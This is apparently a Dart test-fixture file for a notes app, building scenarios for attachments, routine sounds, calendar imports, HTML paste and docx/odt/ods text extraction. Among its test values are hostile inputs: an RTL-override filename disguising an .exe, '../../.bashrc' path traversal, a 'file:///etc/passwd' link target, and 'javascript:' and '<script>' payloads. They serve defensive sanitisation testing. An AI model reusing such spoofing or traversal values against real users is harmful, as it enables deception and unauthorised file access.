      notes.setAttachmentText(lease.id, docx, '');
      final letter = notes.capture(
        '',
        files: [
          NewFile(
            name: 'Brief.odt',
            mediaType: 'application/vnd.oasis.opendocument.text',
            bytes: _attachmentInputs['Brief.odt']!,
          ),
        ],
      );
      final odt = letter.attachments.single;
      if (FileTexts.read(odt.kind, store.file(odt.hash)!) case TextRead(
        :final text,
      )) {
        notes.setAttachmentText(letter.id, odt.hash, text);
      }
      final bills = notes.capture(
        'Bills',
        place: papers,
        files: [
          NewFile(name: 'Costs.xlsx', bytes: _attachmentInputs['Costs.xlsx']!),
          NewFile(name: 'power.txt', bytes: _bytesOf('Power bill March')),
        ],
      );
      final [xlsx, txt] = [for (final a in bills.attachments) a.hash];
      notes.setAttachmentText(bills.id, xlsx, 'Costs\nRent\t950.5');
      notes.setAttachmentText(bills.id, txt, 'Power bill March');
      notes.removeAttachment(bills.id, txt);
      final target = notes.capture('Moving');
      final plan = notes.capture(
        '',
        files: [
          NewFile(name: 'Plan.ods', bytes: _attachmentInputs['Plan.ods']!),
        ],
      );
      notes.merge(plan.id, target.id);
      notes.attachFile(
        target.id,
        NewFile(
          name: 'boxes.csv',
          mediaType: 'application/octet-stream',
          bytes: _bytesOf('box;room'),
        ),
      );
      final gone = notes.capture(
        'Old',
        files: [NewFile(name: 'old.txt', bytes: _bytesOf('old'))],
      );
      notes.trash(gone.id);
      // As another Device's app would write it, which this one reads as
      // data: a name of folders and marks that turn the text, a size
      // that is no whole number, a type of another shape and pages below
      // zero.
      store.append(
        lease.id,
        NoteKeys.file('c' * 64),
        r'{"name":"C:\\x\\inv\u202Efdp.exe","pages":-1,"size":3.0,'
        r'"type":"Application/X-Thing; a=b"}',
      );
      final mail = notes.capture(
        'Your invoice',
        files: [
          for (final name in const ['Invoice', 'Terms', 'Report'])
            NewFile(
              name: '$name.pdf',
              mediaType: 'application/pdf',
              bytes: _bytesOf('%PDF-1.4 $name'),
            ),
        ],
      );
      final [invoice, terms, _] = [for (final a in mail.attachments) a.hash];
      notes.setAttachmentPages(mail.id, invoice, 3);
      notes.setAttachmentPages(mail.id, terms, 11);
      notes.moveAttachment(mail.id, terms, bills.id);
      notes.moveAttachment(bills.id, xlsx, letter.id);
      final again = notes.capture(
        'Boxes again',
        files: [NewFile(name: 'again.csv', bytes: _bytesOf('box;room'))],
      );
      notes.moveAttachment(again.id, again.attachments.single.hash, target.id);
      notes.noteOfAttachment(lease.id, md);
      final ticket = notes.capture(
        'Ticket',
        files: [NewFile(name: 'ticket.txt', bytes: _bytesOf('Seat 12'))],
      );
      notes.merge(ticket.id, lease.id);
      notes.noteOfAttachment(ticket.id, ticket.attachments.single.hash);
      final secret = notes.capture(
        'Secret',
        files: [NewFile(name: 'secret.txt', bytes: _bytesOf('Not for AI'))],
      );
      store.setHiddenFromAi(secret.id, true);
      notes.noteOfAttachment(secret.id, secret.attachments.single.hash);
    },
  ),
  (
    name: 'rings',
    about:
        'A Routine\'s Ring (obf-1256): Routines ringing with a shipped '
        'sound, one set twice to the same, one escalating with a sound and '
        'a Re-nag interval of its own (obf-1257), one without, an all-day '
        'one given a sound and back the Device\'s, and one with its own '
        'Re-nag and Escalation whose Ring a later version wrote.',
    build: (store) {
      final routines = Routines(store);
      final daily = Recurrence.parse('FREQ=DAILY');
      final pills = routines.create(
        'Take the pills',
        Schedule(start: Day(2026, 1, 1), times: [_at(8), _at(20)], rule: daily),
      );
      routines.setSound(pills.id, 'marimba');
      routines.setSound(pills.id, 'marimba');
      final door = routines.create(
        'Lock the door',
        Schedule(start: Day(2026, 1, 1), times: [_at(21)], rule: daily),
      );
      routines.setEscalation(door.id, 2);
      routines.setSound(door.id, 'urgent');
      routines.setRenag(door.id, const Duration(minutes: 5));
      routines.create(
        'Water the plants',
        Schedule(start: Day(2026, 1, 1), times: [_at(18)], rule: daily),
      );
      final walk = routines.create(
        'Walk',
        Schedule(start: Day(2026, 1, 1), times: const [], rule: daily),
      );
      routines.setSound(walk.id, 'bell');
      routines.setSound(walk.id, null);
      final stretch = routines.create(
        'Stretch',
        Schedule(start: Day(2026, 1, 2), times: [_at(9)], rule: daily),
      );
      routines.setSound(stretch.id, 'pulse');
      routines.setRenag(stretch.id, const Duration(minutes: 20));
      routines.setEscalation(stretch.id, 1);
      // As a later version writes it.
      store.append(stretch.id, RoutineKeys.ringVersion, '2');
    },
  ),
  (
    name: 'own-sounds',
    about:
        'Sounds of one\'s own (obf-1258): a Routine ringing with a picked '
        'file, set twice to the same; one with a recording, then a picked '
        'file in its place; one with a sound of its own, then a shipped '
        'one; one ringing the first one\'s sound and then none, which keeps '
        'its bytes; one whose sound a later version wrote with a name to '
        'clean, no whole milliseconds and no bytes; and one in a Shared '
        'Area with Ben as its Member. `sounds/` holds the bytes kept. Read '
        'again with entries from elsewhere: the writer\'s second Device '
        'chose the chime for the door meanwhile (`desk.jsonl`) and this '
        'Device\'s next change lets the sound left behind go '
        '(`next.jsonl`); Ben, as a modified app would, rings a sound of his '
        'own on the shared Routine (`ben.jsonl`), which counts for nothing '
        '(`own_sounds.json`).',
    build: (store) {
      final routines = Routines(store);
      final daily = Recurrence.parse('FREQ=DAILY');
      Schedule at(int hour) =>
          Schedule(start: Day(2026, 1, 1), times: [_at(hour)], rule: daily);
      final pills = routines.create('Take the pills', at(8)).id;
      routines
        ..setOwnSound(
          pills,
          _ownSound('pills'),
          name: 'C:\\x\\Pills\u202E.m4a',
          ms: 4000,
        )
        ..setOwnSound(pills, _ownSound('pills'), ms: 1);
      final door = routines.create('Lock the door', at(21)).id;
      routines
        ..setOwnSound(door, _ownSound('door'), ms: 2500)
        ..setOwnSound(
          door,
          _ownSound('door, picked'),
          name: 'Door.m4a',
          ms: 29999,
        );
      final walk = routines.create('Walk', at(10)).id;
      routines
        ..setOwnSound(walk, _ownSound('walk'), ms: 1000)
        ..setSound(walk, 'bell');
      final water = routines.create('Water the plants', at(18)).id;
      routines
        ..setOwnSound(water, _ownSound('pills'), ms: 4000)
        ..setSound(water, null);
      // As a later version writes it, its bytes never here.
      final odd = routines.create('Stretch', at(9)).id;
      final hash = 'e' * 64;
      store
        ..append(
          odd,
          RoutineKeys.soundFile(hash),
          r'{"ms":3.5,"name":"/x/../y\u0007z.m4a "}',
        )
        ..append(odd, RoutineKeys.sound, '${RoutineKeys.ownSoundPrefix}$hash');
      final family = store.share(Places(store).addArea('Family').id);
      final ben = deviceIdFromKey(SigningKey.fromSeed(_restoredSeed).publicKey);
      store.invite(family, ben, role: AreaRole.member, profile: ben);
      final cat = routines
          .spawn(Notes(store).capture('Feed the cat', place: family).id, at(7))
          .id;
      routines.setOwnSound(cat, _ownSound('cat'), name: 'Cat.m4a', ms: 2000);
      _ownSoundIds
        ..clear()
        ..addAll({'door': door, 'cat': cat});
    },
  ),
  (
    name: 'calendar-files',
    about:
        'Importing calendar files (obf-1407, ADR 0006): Notes "Trip" in an '
        'Area "Work" and "Later", Unsorted, and a Routine "Pills" twice a '
        'day. Trip imports a Google export (a weekly series in a named zone '
        'that ends in UTC, with its place and description; an all-day '
        'birthday every year; a time in UTC that is the next day here; and '
        'one each called off, without a start, without a title, repeating '
        'by a rule the app has none for, with a date left out, and over), '
        'then the same again, which adds nothing. Later imports an Outlook '
        'invitation of lines ending in LF, a quoted zone and a letter cut '
        'by a fold, with an event without an id and one twice; then, with '
        "the first one's Note in the trash, the same again, which brings "
        "that one back as a new Note. The app's own export, Pills and a "
        'party long gone from here, brings the party. '
        '`calendar_files.json` holds what each file reads as and the Notes '
        'each import made; the files are in `inputs/`.',
    build: _calendarFiles,
  ),
];

/// The bytes of an `.m4a` as a sound of one's own holds them (obf-1258):
/// `ftyp` at byte 4, then [tail] to tell them apart.
Uint8List _ownSound(String tail) => Uint8List.fromList([
  0,
  0,
  0,
  0x18,
  ...utf8.encode('ftypM4A '),
  0,
  0,
  0,
  0,
  ...utf8.encode(tail),
]);

/// The Routines of the `own-sounds` scenario the entries from elsewhere
/// write on.
final _ownSoundIds = <String, String>{};

/// [text] as bytes.
Uint8List _bytesOf(String text) => Uint8List.fromList(utf8.encode(text));

/// The zipped files the `attachments` scenario attaches, by name: the
/// desktop core attaches the same bytes, written out under `inputs/`.
final _attachmentInputs = {
  'Empty.docx': _zipOf({'word/document.xml': '<w:p/>'}),
  'Brief.odt': _zipOf({
    'mimetype': 'application/vnd.oasis.opendocument.text',
    'content.xml':
        '<office:body><office:text><text:p>Grüße aus Bern'
        '<text:s text:c="2"/>😀 ﬁ</text:p></office:text></office:body>',
  }),
  'Costs.xlsx': _zipOf(_workbook),
  'Plan.ods': _zipOf({'content.xml': '<a/>'}),
};

/// Rich pastes (obf-1174): the HTML and the text of a clipboard and the
/// Markdown pasted, null where the text is pasted as it is.
List<Map<String, Object?>> _htmlMarkdown() {
  const own =
      '# Plan\n- **bold** ==marked== ~~gone~~\n| a | b |\n| --- | --- |';
  final cases = <(String, String)>[
    (
      '<p>A <b>bold</b> and <i>italic</i> <s>gone</s> <code>x = 1</code> '
          '<a href="https://example.org">link</a>.</p>',
      'A bold and italic gone x = 1 link.',
    ),
    (
      '<h1>Title</h1><h3>Small</h3><ul><li>one</li><li>two<ul><li>deeper'
          '<ul><li>deepest<ul><li>too deep</li></ul></li></ul></li></ul>'
          '</li></ul><ol><li>first<li>second</ol>',
      '',
    ),
    (
      '<table><tr><th>Name</th><th>Age</th></tr><tr><td colspan="2">Both '
          '<b>x</b></td></tr><tr><td>Ann</td><td><code>a|b</code></td></tr>'
          '<tr><td><table><tr><td>inner</td></tr></table></td><td>'
          '<pre>p  re\nline</pre></td></tr><tr><td></td></tr></table>',
      '',
    ),
    (
      '<p>Run:</p><pre><code>\nif x:\n    y()\n```\n\n</code></pre>'
          '<pre>  </pre><pre>a<br>b<span style="color:red">c</span></pre>',
      '',
    ),
    (
      '<meta charset="utf-8"><b style="font-weight:normal;" '
          'id="docs-internal-guid-1"><p dir="ltr"><span style="font-weight:'
          '700;">Strong</span><span style="font-weight:400;"> words</span>'
          '</p><ul><li dir="ltr"><p dir="ltr"><span style="font-style:'
          'italic">item</span></p><p>more</p></li></ul></b>',
      'Strong words',
    ),
    (
      '<html><head><style>p {margin:0}</style><title>x</title></head>'
          '<body lang=DE><p class=MsoNormal><b>Plan</b><o:p></o:p></p>'
          "<p class=MsoListParagraphCxSpFirst style='mso-list:l0 level1 "
          "lfo1'><![if !supportLists]><span>1.<span>&nbsp;&nbsp; </span>"
          '</span><![endif]>Eggs<o:p></o:p></p><p class=MsoListParagraph'
          "CxSpMiddle style='mso-list:l0 level2 lfo1'><![if !support"
          "Lists]><span style='font-family:\"Courier New\"'>o<span>&nbsp; "
          '</span></span><![endif]>Milk</p><p style="mso-list:l1 level4 '
          'lfo2"><![if !supportLists]>a)<![endif]>deep</p>'
          '<p class=MsoNormal>&nbsp;</p><p class=MsoNormal>Gr&uuml;&szlig;e'
          "<br style='mso-special-character:line-break'><![if !support"
          'LineBreakNewLine]><br><![endif]></p></body></html>',
      'Plan\nEggs\nMilk',
    ),
    (
      '<div><div>Hi *all* # 1. [x]<br>see <em>this</em><br></div>'
          '<div><br></div><div>bye</div></div>',
      '',
    ),
    ('<p>Just <span>words</span></p>', 'Just words'),
    (
      '<p>* no item, _no_ *mark* [x](y) | a | b ~~ `</p><p># no heading</p>'
          '<p>1. no number</p>',
      '* no item',
    ),
    (
      '<p><u>under</u> <img src="x.png"> <a href="javascript:x()">no</a></p>',
      '',
    ),
    (Markdown.html(own), own),
    ('<html><body>${Markdown.html(own)}</body></html>', own),
    (Markdown.html(own), 'other text'),
    (
      '<script>if (a < b) document.write("<b>x</b>")</script><!-- <b>no</b> '
          '--><P>1 < 2 and <STRONG>yes</STRONG> &amp; &unknown; &#x1F600; '
          '&#128512; &#0; &#xD800;</P><style>b{}</STYLE><p>😀 <i>ü</i></p>',
      '',
    ),
    (
      '<p style="text-decoration: underline line-through">struck</p>'
          '<p><del style="text-decoration:none">kept</del> <em style='
          '"font-style:normal">plain</em> <span style="font-weight: bolder">'
          'b</span><span style="font-style:oblique 10deg">i</span></p>',
      '',
    ),
    (
      '<p><a href=https://example.org/a_(b)>unquoted</a> <a href="mailto:'
          'x@y.org">mail</a> <a href="https://x.org/a b">space</a> '
          '<a>none</a> <a href="https://x.org/(">open</a></p>',
      '',
    ),
    (
      '<p>``tick`` <code>`a``</code> <b><code>c</code></b> <code> s </code>'
          '</p><h2><b>Bold</b> <code>head</code><br>line</h2>',
      '',
    ),
    ('<p>a\r\n  b\t<b>  c  </b>  d</p>\r\n<p>   </p>', ''),
    ('<p><b>unended', ''),
    ('<p><b>cut</b> <i', ''),
    ('<p><!-- open', ''),
    ('<li>outside a list <b>x</b></li><p>after</p>', ''),
    ('<blockquote><p><b>quoted</b></p></blockquote><hr><p>end</p>', ''),
    ('', ''),
  ];
  return [
    for (final (html, text) in cases)
      {
        'html': html,
        'text': text,
        'markdown': FileTexts.pastedMarkdown(html, text),
      },
  ];
}

/// The texts of attached files, the kinds of names and the values of
/// attached files as both cores read them (ADR 0047).
Map<String, Object?> _fileTexts() {
  Uint8List stored(Map<String, String> parts) {
    final archive = Archive();
    for (final MapEntry(:key, :value) in parts.entries) {
      archive.add(
        ArchiveFile.bytes(key, utf8.encode(value))
          ..compression = CompressionType.none,
      );
    }
    return ZipEncoder().encodeBytes(archive, modified: DateTime.utc(2026));
  }

  Uint8List bytes(List<int> list) => Uint8List.fromList(list);
  final latin1Part = Archive()
    ..add(
      ArchiveFile.bytes('word/document.xml', [
        ...utf8.encode('<w:p><w:t>Gr'),
        0xfc,
        ...utf8.encode('</w:t></w:p>'),
      ])..compression = CompressionType.deflate,
    );
  final files = <(String, String, Uint8List)>[
    (
      'Letter.docx',
      '',
      _zipOf({
        'word/document.xml':
            '<?xml version="1.0"?><w:document xmlns:w="x"><w:body>'
            '<w:p><w:r><w:t>Dear Ms Weber,</w:t></w:r></w:p>'
            '<w:p><w:r><w:t xml:space="preserve">Total: </w:t><w:tab/>'
            '<w:t>12 &amp; 50 &#8364; &#x1F600; &#0; &nbsp;</w:t></w:r>'
            '<w:del><w:r><w:delText>gone</w:delText></w:r></w:del>'
            '<w:r><w:br/><w:t>next</w:t><w:cr/><w:t/></w:r></w:p>'
            '<w:p/><!-- a <w:t>comment</w:t> --><w:p><w:r>'
            '<w:instrText>PAGE</w:instrText>'
            "<w:t a='>'><![CDATA[a<b]]></w:t></w:r></w:p>"
            '</w:body></w:document>',
        'word/header1.xml': '<w:p><w:t>Not read</w:t></w:p>',
      }),
    ),
    (
      'stored.docx',
      '',
      stored({
        'word/document.xml': '<w:p><w:t>Stored, not deflated</w:t></w:p>',
      }),
    ),
    (
      'latin.docx',
      '',
      ZipEncoder().encodeBytes(latin1Part, modified: DateTime.utc(2026)),
    ),
    ('Broken.docx', '', _bytesOf('PK\u0003\u0004 broken')),
    ('no-part.docx', '', _zipOf({'other.xml': '<w:t>x</w:t>'})),
    (
      'Formats.docx',
      '',
      _zipOf({
        'word/document.xml':
            '<w:document xmlns:w="w" xmlns:r="r"><w:body>'
            '<w:p><w:pPr><w:pStyle w:val="Title"/></w:pPr><w:r><w:rPr>'
            '<w:b/></w:rPr><w:t>Lease</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:pStyle w:val="berschrift2"/><w:tabs><w:tab/>'
            '</w:tabs></w:pPr><w:r><w:t>Rent</w:t><w:br/><w:t>and more'
            '</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:pStyle w:val="Heading5"/></w:pPr><w:r><w:t>'
            'Deep</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:pStyle w:val="berschrift2"/><w:outlineLvl '
            'w:val="9"/></w:pPr><w:r><w:t>Body</w:t></w:r></w:p>'
            '<w:p><w:r><w:t xml:space="preserve">Pay </w:t></w:r><w:r>'
            '<w:rPr><w:b/></w:rPr><w:t xml:space="preserve">900 € </w:t>'
            '</w:r><w:r><w:rPr><w:b/><w:i/></w:rPr><w:t>now</w:t></w:r>'
            '<w:r><w:t>, see </w:t></w:r><w:hyperlink r:id="rId9"><w:r>'
            '<w:rPr><w:rStyle w:val="Strong"/></w:rPr><w:t>the site</w:t>'
            '</w:r></w:hyperlink><w:r><w:t>. 3 * 4 = 12 | x_y_z </w:t>'
            '</w:r><w:hyperlink r:id="rId8"><w:r><w:t>file</w:t></w:r>'
            '</w:hyperlink><w:hyperlink r:id="rId7"><w:r><w:t> odd </w:t>'
            '</w:r></w:hyperlink><w:hyperlink w:anchor="top"><w:r><w:t>'
            'top</w:t></w:r></w:hyperlink></w:p>'
            '<w:p><w:r><w:rPr><w:b w:val="0"/><w:i w:val="true"/></w:rPr>'
            '<w:t>lean</w:t><w:br/><w:t xml:space="preserve"> two </w:t>'
            '</w:r><w:r><w:rPr><w:rStyle w:val="Strong"/><w:b '
            'w:val="false"/></w:rPr><w:t>off</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="1"/>'
            '</w:numPr></w:pPr><w:r><w:t>first</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:numPr><w:ilvl w:val="3"/><w:numId w:val="1"/>'
            '</w:numPr></w:pPr><w:r><w:t>inner</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:pStyle w:val="ListNumber"/></w:pPr><w:r><w:t>'
            '- one</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:numPr><w:numId w:val="3"/></w:numPr></w:pPr>'
            '<w:r><w:t>no mark</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:numPr><w:numId w:val="0"/></w:numPr></w:pPr>'
            '<w:r><w:t>not listed</w:t></w:r></w:p>'
            '<w:p><w:pPr><w:numPr><w:numId w:val="7"/></w:numPr></w:pPr>'
            '<w:r><w:t>unknown list</w:t></w:r></w:p>'
            '<w:tbl><w:tr><w:tc><w:p><w:r><w:t>Item</w:t></w:r></w:p></w:tc>'
            '<w:tc><w:tcPr><w:gridSpan w:val="2"/></w:tcPr><w:p><w:r><w:t>'
            'Cost|€</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>Due'
            '</w:t></w:r></w:p></w:tc></w:tr>'
            '<w:tr><w:tc><w:p><w:r><w:t>Rent</w:t></w:r></w:p><w:p><w:r>'
            '<w:t>warm</w:t><w:tab/><w:t>x</w:t></w:r></w:p></w:tc><w:tc>'
            '<w:p><w:r><w:rPr><w:b/></w:rPr><w:t>900</w:t></w:r></w:p>'
            '<w:tbl><w:tr><w:tc><w:p><w:r><w:t>in</w:t></w:r></w:p></w:tc>'
            '</w:tr></w:tbl></w:tc></w:tr><w:tr><w:tc><w:p/></w:tc></w:tr>'
            '</w:tbl>'
            '<w:tbl><w:tr><w:tc><w:p/></w:tc></w:tr></w:tbl>'
            '<w:p><w:r><w:t># not a heading</w:t></w:r></w:p>'
            '<w:p><w:r><w:t>Box: </w:t></w:r><w:r><w:pict><w:txbxContent>'
            '<w:p><w:r><w:t>in a box</w:t></w:r></w:p></w:txbxContent>'
            '</w:pict></w:r><w:r><w:t>after</w:t></w:r></w:p>'
            '</w:body></w:document>',
        'word/styles.xml':
            '<w:styles xmlns:w="w"><w:style w:type="paragraph" '
            'w:styleId="berschrift2"><w:name w:val="heading 2"/><w:pPr>'
            '<w:outlineLvl w:val="1"/><w:rPr><w:i/></w:rPr></w:pPr><w:rPr>'
            '<w:b/></w:rPr></w:style><w:style w:type="paragraph" '
            'w:styleId="Heading5"><w:name w:val="Heading 5"/><w:basedOn '
            'w:val="Normal"/></w:style><w:style w:type="paragraph" '
            'w:styleId="Normal"><w:name w:val="Normal"/></w:style>'
            '<w:style w:type="character" w:styleId="Strong"><w:name '
            'w:val="Strong"/><w:rPr><w:b/></w:rPr></w:style>'
            '<w:style w:type="paragraph" w:styleId="ListNumber"><w:name '
            'w:val="List Number"/><w:basedOn w:val="Loop"/><w:pPr><w:numPr>'
            '<w:numId w:val="2"/></w:numPr></w:pPr></w:style>'
            '<w:style w:type="paragraph" w:styleId="Loop"><w:basedOn '
            'w:val="ListNumber"/></w:style></w:styles>',
        'word/numbering.xml':
            '<w:numbering xmlns:w="w"><w:abstractNum w:abstractNumId="0">'
            '<w:lvl w:ilvl="0"><w:numFmt w:val="bullet"/></w:lvl><w:lvl '
            'w:ilvl="3"><w:numFmt w:val="lowerLetter"/></w:lvl>'
            '</w:abstractNum><w:abstractNum w:abstractNumId="5"><w:lvl '
            'w:ilvl="0"><w:numFmt w:val="decimal"/></w:lvl></w:abstractNum>'
            '<w:abstractNum w:abstractNumId="6"><w:lvl w:ilvl="0"><w:numFmt '
            'w:val="none"/></w:lvl></w:abstractNum><w:num w:numId="1">'
            '<w:abstractNumId w:val="0"/></w:num><w:num w:numId="2">'
            '<w:abstractNumId w:val="5"/></w:num><w:num w:numId="3">'
            '<w:abstractNumId w:val="6"/><w:lvlOverride w:ilvl="0"><w:lvl '
            'w:ilvl="0"><w:numFmt w:val="decimal"/></w:lvl></w:lvlOverride>'
            '</w:num></w:numbering>',
        'word/_rels/document.xml.rels':
            '<Relationships><Relationship Id="rId9" Type="hyperlink" '
            'Target=" https://example.org/a b " TargetMode="External"/>'
            '<Relationship Id="rId8" Target="file:///etc/passwd"/>'
            '<Relationship Id="rId7" Target="HTTP://x.org/(a"/>'
            '</Relationships>',
      }),
    ),
    (
      'Plain.docx',
      '',
      _zipOf({
        'word/document.xml':
            '<w:p><w:r><w:t>3 * 4 = 12, a_b and [x]</w:t></w:r></w:p>'
            '<w:p><w:r><w:t>- not a list</w:t></w:r></w:p>',
      }),
    ),
    (
      'Formats.odt',
      '',
      _zipOf({
        'content.xml':
            '<office:document-content><office:automatic-styles>'
            '<style:style style:name="T1" style:family="text">'
            '<style:text-properties fo:font-weight="bold"/></style:style>'
            '<style:style style:name="T2" style:family="text" '
            'style:parent-style-name="Emph"/>'
            '<style:style style:name="T3" style:family="text">'
            '<style:text-properties fo:font-weight="700" '
            'fo:font-style="normal"/></style:style>'
            '<style:style style:name="P1" style:family="paragraph">'
            '<style:text-properties fo:font-style="oblique" '
            'style:font-weight-asian="bold"/></style:style>'
            '<text:list-style style:name="L1"><text:list-level-style-number '
            'text:level="1" style:num-format="1"/><text:list-level-style-bullet '
            'text:level="2"/><text:list-level-style-number text:level="3" '
            'style:num-format=""/></text:list-style>'
            '</office:automatic-styles><office:body><office:text>'
            '<text:tracked-changes><text:changed-region><text:deletion>'
            '<text:p>old</text:p></text:deletion></text:changed-region>'
            '</text:tracked-changes>'
            '<text:h text:outline-level="1">Lease</text:h>'
            '<text:h text:outline-level="3">Deep</text:h><text:h>None</text:h>'
            '<text:p>Pay <text:span text:style-name="T1">900 </text:span>'
            '<text:span text:style-name="T2">now</text:span> at <text:a '
            'xlink:href="mailto:a@b.de">mail</text:a><text:s text:c="2"/>'
            '<text:a xlink:href="javascript:x">js</text:a></text:p>'
            '<text:p text:style-name="P1">all <text:span '
            'text:style-name="T3">strong<text:line-break/>both</text:span>'
            '</text:p>'
            '<text:list text:style-name="L1"><text:list-header><text:p>head'
            '</text:p></text:list-header><text:list-item><text:p>one'
            '</text:p><text:p>more</text:p><text:list><text:list-item>'
            '<text:p>inner</text:p><text:list><text:list-item><text:p>third'
            '</text:p></text:list-item></text:list></text:list-item>'
            '</text:list></text:list-item><text:list-item><text:h '
            'text:outline-level="2">Listed heading</text:h></text:list-item>'
            '<text:list-item><text:p>two <text:note><text:note-body><text:p>'
            'a note</text:p></text:note-body></text:note>end</text:p>'
            '</text:list-item></text:list>'
            '<text:list><text:list-item><text:p>plain bullet</text:p>'
            '</text:list-item></text:list>'
            '<table:table><table:table-row><table:table-cell><text:p>A'
            '</text:p></table:table-cell><table:table-cell '
            'table:number-columns-repeated="2"><text:p>B|</text:p>'
            '</table:table-cell><table:covered-table-cell/>'
            '<table:table-cell table:number-columns-repeated="500"/>'
            '</table:table-row><table:table-row '
            'table:number-columns-repeated="3"><table:table-cell '
            'table:number-columns-repeated="3"/></table:table-row>'
            '<table:table-row table:number-rows-repeated="2">'
            '<table:table-cell><text:p><text:span text:style-name="T1">1'
            '</text:span></text:p><text:list><text:list-item><text:p>x'
            '</text:p></text:list-item></text:list></table:table-cell>'
            '</table:table-row></table:table>'
            '<text:p>after</text:p></office:text></office:body>'
            '</office:document-content>',
        'styles.xml':
            '<office:document-styles><office:styles><style:style '
            'style:name="Emph" style:family="text"><style:text-properties '
            'fo:font-style="italic"/></style:style></office:styles>'
            '</office:document-styles>',
      }),
    ),
    ('Costs.xlsx', '', _zipOf(_workbook)),
    (
      'Brief',
      'application/vnd.oasis.opendocument.text',
      _zipOf({
        'content.xml':
            '<office:document-content><office:automatic-styles><style:style/>'
            '</office:automatic-styles><office:body><office:text>'
            '<text:tracked-changes><text:changed-region><text:deletion>'
            '<text:p>old</text:p></text:deletion></text:changed-region>'
            '</text:tracked-changes>'
            '<text:h text:outline-level="1">Lease</text:h>'
            '<text:p>A<text:s text:c="3"/>B<text:tab/>C<text:line-break/>D '
            '<text:span>E</text:span><text:s text:c="0x2"/>F'
            '<text:s text:c="500"/>|</text:p>'
            '<text:p/><text:p>Grüße 😀<text:s/>ﬁ</text:p></office:text>'
            '</office:body></office:document-content>',
      }),
    ),
    (
      'Plan.ods',
      '',
      _zipOf({
        'content.xml':
            '<office:body><office:spreadsheet><table:table table:name="Plan">'
            '<table:table-row><table:table-cell><text:p>Mon</text:p>'
            '</table:table-cell><table:table-cell '
            'table:number-columns-repeated="2"><text:p>x\ty</text:p>'
            '</table:table-cell><table:table-cell '
            'table:number-columns-repeated="1000"/></table:table-row>'
            '<table:table-row table:number-rows-repeated="1048000">'
            '<table:table-cell table:number-columns-repeated="1024"/>'
            '</table:table-row><table:table-row '
            'table:number-rows-repeated="2"><table:table-cell/>'
            '<table:table-cell><text:p>a</text:p><text:p>b<text:s '
            'text:c="2"/>c</text:p></table:table-cell>'
            '<table:covered-table-cell/></table:table-row>'
            '</table:table><table:table table:name="None"/>'
            '<table:table table:name="Two"><table:table-row '
            'table:number-rows-repeated="0"><table:table-cell>'
            '<text:p>z</text:p></table:table-cell></table:table-row>'
            '</table:table></office:spreadsheet></office:body>',
      }),
    ),
    (
      'notes.md',
      '',
      bytes([
        0xef, 0xbb, 0xbf, ...utf8.encode('# Title\r\n\r\n\r\n\r\nline  \r'), //
        0x07, ...utf8.encode('end\n'),
      ]),
    ),
    (
      'old.TXT',
      '',
      bytes([...utf8.encode('Gr'), 0xfc, 0xdf, 0x65, 0x20, 0x80]),
    ),
    ('zero.txt', '', bytes([0x61, 0, 0x62])),
    ('list', 'text/csv', _bytesOf('a;b\n\n\n\nc;d\t\t ')),
    ('Scan.pdf', '', _bytesOf('%PDF-1.4 scan')),
    ('archive.zip', 'application/zip', _zipOf({'a.txt': 'a'})),
  ];
  const values = [
    '{"name":"Lease.pdf","pages":2,"size":14,"type":"application/pdf"}',
    '{"computer":true,"name":"Scan.pdf","pages":40,"size":9,"type":"application/pdf"}',
    r'{"name":"../../.bashrc","size":5,"type":"Text/Plain; charset=utf-8"}',
    r'{"computer":"yes","name":"inv\u202Efdp.exe\u0007","pages":1.0,"size":-3,"type":"<script>"}',
    '{"name":"..","pages":9007199254740993,"size":9007199254740992}',
    '{"name":" ","size":18446744073709551615}',
    '{"name":"a","size":1e3,"type":"a/b/c"}',
    '{"computer":false,"name":"x","type":"text/"}',
    '{"name":"z","pages":-0.0,"size":-0.0}',
    '{"name":"y","name":"twice","pages":3,"pages":"4"}',
    '',
    'null',
    '[1]',
    '"name"',
    '{"name":3}',
    '{',
    'added',
  ];
  const names = [
    'Brief.pdf',
    r'C:\Users\ann\ Brief.pdf ',
    '/home/ann/.hidden',
    '.',
    '..',
    'a\u200Fb\u2066c\u200Ed\u0085e',
    ' \u00a0Grüße.odt\u00a0',
    '',
  ];
  const types = [
    'application/pdf',
    'Application/PDF; q=1',
    'application/vnd.oasis.opendocument.text',
    'text',
    'text/',
    '/plain',
    'tëxt/plain',
    'a b/c',
    'x/y+z.1-2_3',
    '',
  ];
  const kinds = [
    ('Brief.PDF', ''),
    ('a.docx', 'application/zip'),
    ('a.XLSX', ''),
    ('a.odt', ''),
    ('a.Ods', ''),
    ('notes.markdown', ''),
    ('a.text', ''),
    ('t.tsv', ''),
    ('scan', 'application/pdf'),
    ('plan.dwg', 'application/pdf'),
    ('plan.dwg', ''),
    ('README', 'text/markdown'),
    ('noending.', 'text/plain'),
    ('a.pdf.zip', ''),
  ];
  return {
    'files': [
      for (final (name, type, data) in files)
        {
          'name': name,
          'type': type,
          'bytes': base64.encode(data),
          'kind': FileTexts.kindOf(name, type).name,
          'read': switch (FileTexts.read(FileTexts.kindOf(name, type), data)) {
            TextRead(:final text) => {'text': text},
            PdfToRead() => 'pdf',
            NoTextRead() => 'nothing',
          },
        },
    ],
    'kinds': [
      for (final (name, type) in kinds)
        {
          'name': name,
          'type': type,
          'kind': FileTexts.kindOf(name, type).name,
          'mediaType': FileTexts.mediaTypeOf(name),
          'markdown': FileTexts.kindOf(name, type).givesMarkdown,
        },
    ],
    'values': [
      for (final value in values)
        {'value': value, 'read': _attachment(Attachment.read('a' * 64, value))},
    ],
    'names': [
      for (final name in names) {'name': name, 'kept': cleanName(name)},
    ],
    'types': [
      for (final type in types) {'type': type, 'kept': cleanType(type)},
    ],
    'computer': [
      for (final (kind, size, pages) in [
        (FileKind.pdf, 1 << 30, 10),
        (FileKind.pdf, 100, 11),
        (FileKind.pdf, 100, null),
        (FileKind.docx, FileTexts.phoneBytes, null),
        (FileKind.ods, FileTexts.phoneBytes + 1, 1),
        (FileKind.text, FileTexts.phoneBytes + 1, null),
        (FileKind.other, 1 << 30, null),
      ])
        {
          'kind': kind.name,
          'size': size,
          'pages': pages,
